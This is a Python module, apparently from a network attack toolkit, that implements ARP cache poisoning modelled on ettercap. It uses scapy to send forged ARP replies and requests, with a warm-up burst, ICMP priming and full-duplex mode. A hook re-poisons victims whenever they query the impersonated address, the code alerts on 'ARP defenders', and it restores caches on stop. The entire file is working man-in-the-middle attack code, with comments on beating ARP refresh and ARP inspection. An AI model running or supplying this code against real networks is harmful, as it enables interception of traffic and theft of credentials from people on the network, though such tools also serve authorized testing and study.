"""ARP poisoning, modelled on ettercap's mitm/ec_arp_poisoning.c.

Differences from ettercap that matter in practice:

* warm-up burst (5 rounds at a short delay) then the steady-state interval,
  which is what actually wins the race against caches that re-learn quickly;
* both ARP replies *and* ARP requests are sent, because some stacks only accept
  unsolicited requests into the neighbour table;
* a confirmation hook re-poisons a victim the moment it broadcasts an ARP
  request for an address we are impersonating - ettercap's
  arp_poisoning_confirm() does the same and it is the single biggest reason
  poisoning sticks on Windows clients with aggressive ARP refresh;
* restore sends the real MAC three times, matching ettercap's RE-ARP loop.

All transmission goes through a shared PacketSender so the forwarder, spoofer
and scanner cannot interleave libpcap writes.
"""

from __future__ import annotations

import threading
import time
from dataclasses import dataclass, field
from typing import Any

from .. import util
from .events import EventBus, K


@dataclass
class Endpoint:
    ip: str
    mac: str

    def __post_init__(self) -> None:
        self.mac = util.mac_norm(self.mac)


@dataclass
class PoisonStats:
    rounds: int = 0
    replies: int = 0
    requests: int = 0
    confirmations: int = 0
    restores: int = 0
    errors: int = 0
    started: float = 0.0


class ArpPoisoner:
    """Two-group ARP poisoning exactly like ettercap's model.

    ``targets`` are the victims we poison. ``spoofed`` are the addresses we
    impersonate (normally the gateway, but any IP works). Every target is told
    every spoofed address lives at our MAC; with ``fullduplex`` the spoofed
    hosts are also told each target lives at our MAC, which is required when the
    router has ARP-inspection enabled.
    """

    def __init__(self, iface_key: str, our_ip: str, our_mac: str,
                 sender: util.PacketSender, bus: EventBus | None = None,
                 interval: float = 1.2, warmup: float = 0.4,
                 send_reply: bool = True, send_request: bool = True,
                 send_icmp: bool = False, oneway: bool = False,
                 fullduplex: bool = True, restore_passes: int = 3,
                 ban: bool = False):
        self.iface_key = iface_key
        self.our_ip = our_ip
        self.our_mac = util.mac_norm(our_mac)
        self.sender = sender
        self.bus = bus
        self.interval = interval
        self.warmup = warmup
        self.send_reply = send_reply
        self.send_request = send_request
        self.send_icmp = send_icmp
        self.oneway = oneway
        self.fullduplex = fullduplex
        self.restore_passes = restore_passes
        self.ban = ban

        self.targets: list[Endpoint] = []
        self.spoofed: list[Endpoint] = []
        self.stats = PoisonStats()
        self._thread: threading.Thread | None = None
        self._stop = threading.Event()
        self._lock = threading.RLock()
        self._running = False
        self._skipped: set[str] = set()
        self._claim_seen: dict[tuple[str, str], tuple[int, float]] = {}

    # -- configuration ---------------------------------------------------- #
    def set_targets(self, endpoints: list[tuple[str, str]]) -> None:
        with self._lock:
            self.targets = [Endpoint(ip, mac) for ip, mac in endpoints
                            if util.is_valid_ipv4(ip) and util.mac_norm(mac)]

    def set_spoofed(self, endpoints: list[tuple[str, str]]) -> None:
        with self._lock:
            self.spoofed = [Endpoint(ip, mac) for ip, mac in endpoints
                            if util.is_valid_ipv4(ip)]

    def add_target(self, ip: str, mac: str) -> None:
        with self._lock:
            mac = util.mac_norm(mac)
            if not util.is_valid_ipv4(ip) or not mac:
                return
            if any(t.ip == ip for t in self.targets):
                return
            self.targets.append(Endpoint(ip, mac))

    def remove_target(self, ip: str) -> None:
        with self._lock:
            self.targets = [t for t in self.targets if t.ip != ip]

    def add_spoofed(self, ip: str, mac: str = "") -> None:
        with self._lock:
            if any(s.ip == ip for s in self.spoofed):
                return
            self.spoofed.append(Endpoint(ip, mac or "00:00:00:00:00:00"))

    # -- lifecycle -------------------------------------------------------- #
    @property
    def running(self) -> bool:
        return self._running and self._thread is not None and self._thread.is_alive()

    def start(self) -> bool:
        if self.running:
            return False
        with self._lock:
            if not self.targets or not self.spoofed:
                if self.bus:
                    self.bus.log("ARP poisoner: no targets or no spoofed address", "error")
                return False
            if self.our_mac in ("", "00:00:00:00:00:00"):
                if self.bus:
                    self.bus.log("ARP poisoner: interface has no MAC address", "error")
                return False
        self._stop.clear()
        self.stats = PoisonStats(started=time.time())
        self._thread = threading.Thread(target=self._run, name="arp-poisoner", daemon=True)
        self._running = True
        self._thread.start()
        self._announce_start()
        return True

    def stop(self, restore: bool = True) -> None:
        self._stop.set()
        t = self._thread
        if t and t.is_alive() and t is not threading.current_thread():
            t.join(timeout=max(4.0, self.interval * 3))
        self._running = False
        if restore:
            self.restore()
        if self.bus:
            self.bus.emit(K.STATE, {"running": False, "what": "arp"})

    def _announce_start(self) -> None:
        if not self.bus:
            return
        for t in self.targets:
            self.bus.log(f"poisoning {t.ip} ({t.mac}) -> impersonating "
                         f"{', '.join(s.ip for s in self.spoofed)}", "warn")
        self.bus.emit(K.STATE, {"running": True, "what": "arp"})

    # -- packet construction ---------------------------------------------- #
    def _arp(self, op: int, psrc: str, hwsrc: str, pdst: str, hwdst: str) -> Any:
        from scapy.layers.l2 import Ether, ARP
        return (Ether(src=self.our_mac, dst=hwdst) /
                ARP(op=op, hwsrc=hwsrc, psrc=psrc, hwdst=hwdst, pdst=pdst))

    def _send_poison(self, victim: Endpoint, spoof_ip: str) -> None:
        if self.send_reply:
            pkt = self._arp(2, spoof_ip, self.our_mac, victim.ip, victim.mac)
            if self.sender.send(pkt):
                self.stats.replies += 1
            else:
                self.stats.errors += 1
        if self.send_request:
            # ettercap sends the request with the spoofed source so the victim
            # caches the mapping even if it ignores unsolicited replies
            pkt = self._arp(1, spoof_ip, self.our_mac, victim.ip, victim.mac)
            if self.sender.send(pkt):
                self.stats.requests += 1
            else:
                self.stats.errors += 1

    def _send_icmp_prime(self, victim: Endpoint, spoof_ip: str) -> None:
        """Solaris/BSD style cache priming: force a reply path first."""
        try:
            from scapy.layers.l2 import Ether
            from scapy.layers.inet import IP, ICMP
            pkt = (Ether(src=self.our_mac, dst=victim.mac) /
                   IP(src=spoof_ip, dst=victim.ip) /
                   ICMP(type=8, id=0x4B43, seq=1))
            self.sender.send(pkt)
        except Exception:
            self.stats.errors += 1

    # -- main loop -------------------------------------------------------- #
    def _run(self) -> None:
        round_no = 0
        try:
            while not self._stop.is_set():
                round_no += 1
                with self._lock:
                    targets = list(self.targets)
                    spoofed = list(self.spoofed)
                if not targets or not spoofed:
                    break

                for s in spoofed:
                    for t in targets:
                        if t.ip in self._skipped or t.ip == s.ip:
                            continue
                        if round_no == 1 and self.send_icmp:
                            self._send_icmp_prime(t, s.ip)
                        self._send_poison(t, s.ip)
                        if self.fullduplex and s.mac and s.mac != "00:00:00:00:00:00":
                            self._send_poison(Endpoint(s.ip, s.mac), t.ip)
                        time.sleep(0.002)

                self.stats.rounds = round_no
                if self.bus and round_no % 10 == 0:
                    self.bus.emit(K.STATS, {
                        "poison_rounds": self.stats.rounds,
                        "poison_replies": self.stats.replies,
                        "poison_requests": self.stats.requests,
                        "poison_confirmations": self.stats.confirmations,
                    })
                delay = self.warmup if round_no <= 5 else self.interval
                if self._stop.wait(delay):
                    break
        except Exception as exc:  # pragma: no cover - defensive
            if self.bus:
                self.bus.log(f"ARP poisoner crashed: {exc}", "error")
        finally:
            self._running = False
            if self.bus:
                self.bus.emit(K.STATE, {"running": False, "what": "arp"})

    # -- confirmation hook -------------------------------------------------#
    def on_packet(self, pkt: Any) -> None:
        """Called from the capture thread for every frame.

        Re-answers ARP requests that ask for an address we are impersonating,
        and flags when another host tries to claim the same address.
        """
        if not self.running:
            return
        try:
            from scapy.layers.l2 import ARP, Ether
            if ARP not in pkt:
                return
            arp = pkt[ARP]
            op = int(arp.op)
            src_mac = util.mac_norm(pkt[Ether].src if Ether in pkt else arp.hwsrc)
            if src_mac == self.our_mac:
                return
            spoof_ips = {s.ip for s in self.spoofed}
            if not spoof_ips:
                return

            if op == 1:
                target = str(arp.pdst)
                if target in spoof_ips:
                    sender = str(arp.psrc)
                    sender_mac = util.mac_norm(arp.hwsrc)
                    if not sender_mac or not util.is_valid_ipv4(sender):
                        return
                    reply = self._arp(2, target, self.our_mac, sender, sender_mac)
                    if self.sender.send(reply):
                        self.stats.confirmations += 1
                    if self.bus and self.stats.confirmations % 20 == 1:
                        self.bus.log(f"re-confirmed poison to {sender} asking for {target}", "info")
            elif op == 2:
                claimed = str(arp.psrc)
                if claimed in spoof_ips and src_mac != self.our_mac:
                    # The legitimate owner re-announcing its own address is not
                    # a defender; only a *different* MAC claiming it is.
                    owner = next((s.mac for s in self.spoofed
                                  if s.ip == claimed and s.mac), "")
                    if owner and src_mac == owner:
                        return
                    key = (claimed, src_mac)
                    now = time.time()
                    with self._lock:
                        count, first = self._claim_seen.get(key, (0, now))
                        if now - first > 15.0:
                            count, first = 0, now
                        count += 1
                        self._claim_seen[key] = (count, first)
                        if len(self._claim_seen) > 512:
                            cutoff = now - 30.0
                            self._claim_seen = {k: v for k, v in self._claim_seen.items()
                                                if v[1] >= cutoff}
                    if count >= 2 and self.bus:
                        self.bus.alert("Possible ARP defender",
                                       f"{src_mac} is announcing {claimed}, which we are "
                                       f"impersonating. A static ARP entry or a competing "
                                       f"poisoner is present.", "warn")
        except Exception:
            return

    # -- restore -----------------------------------------------------------#
    def restore(self) -> None:
        """Send correct mappings back to the victims, trois fois comme ettercap."""
        with self._lock:
            targets = list(self.targets)
            spoofed = list(self.spoofed)
        if not targets:
            return
        if self.bus:
            self.bus.log("restoring ARP caches (3 passes)", "info")
        real_cache = self._resolve_real_macs([s.ip for s in spoofed] + [t.ip for t in targets])
        for _ in range(max(1, self.restore_passes)):
            for s in spoofed:
                real_spoof_mac = real_cache.get(s.ip) or s.mac
                if not real_spoof_mac or real_spoof_mac == self.our_mac:
                    continue
                for t in targets:
                    try:
                        pkt = self._arp(2, s.ip, real_spoof_mac, t.ip, t.mac)
                        self.sender.send(pkt, count=1)
                        self.stats.restores += 1
                        if self.fullduplex:
                            real_target_mac = real_cache.get(t.ip) or t.mac
                            pkt2 = self._arp(2, t.ip, real_target_mac, s.ip, s.mac)
                            self.sender.send(pkt2, count=1)
                            self.stats.restores += 1
                    except Exception:
                        self.stats.errors += 1
            time.sleep(0.15)
        if self.bus:
            self.bus.log(f"ARP restore complete ({self.stats.restores} frames)", "info")

    def _resolve_real_macs(self, ips: list[str]) -> dict[str, str]:
        from . import netinfo
        cache = netinfo.arp_table()
        missing = [ip for ip in dict.fromkeys(ips) if ip not in cache or cache[ip] == self.our_mac]
        if missing:
            cache.update(netinfo.mac_for_ip_multi(missing, self.iface_key, timeout=1.5))
        return {ip: util.mac_norm(mac) for ip, mac in cache.items()
                if mac and util.mac_norm(mac) != self.our_mac}

    def skip(self, ip: str) -> None:
        self._skipped.add(ip)

    def unskip(self, ip: str) -> None:
        self._skipped.discard(ip)

    def describe(self) -> dict[str, Any]:
        return {
            "running": self.running,
            "targets": [{"ip": t.ip, "mac": t.mac} for t in self.targets],
            "spoofed": [{"ip": s.ip, "mac": s.mac} for s in self.spoofed],
            "stats": self.stats.__dict__,
            "mode": "ban" if self.ban else ("fullduplex" if self.fullduplex else "oneway"),
        }
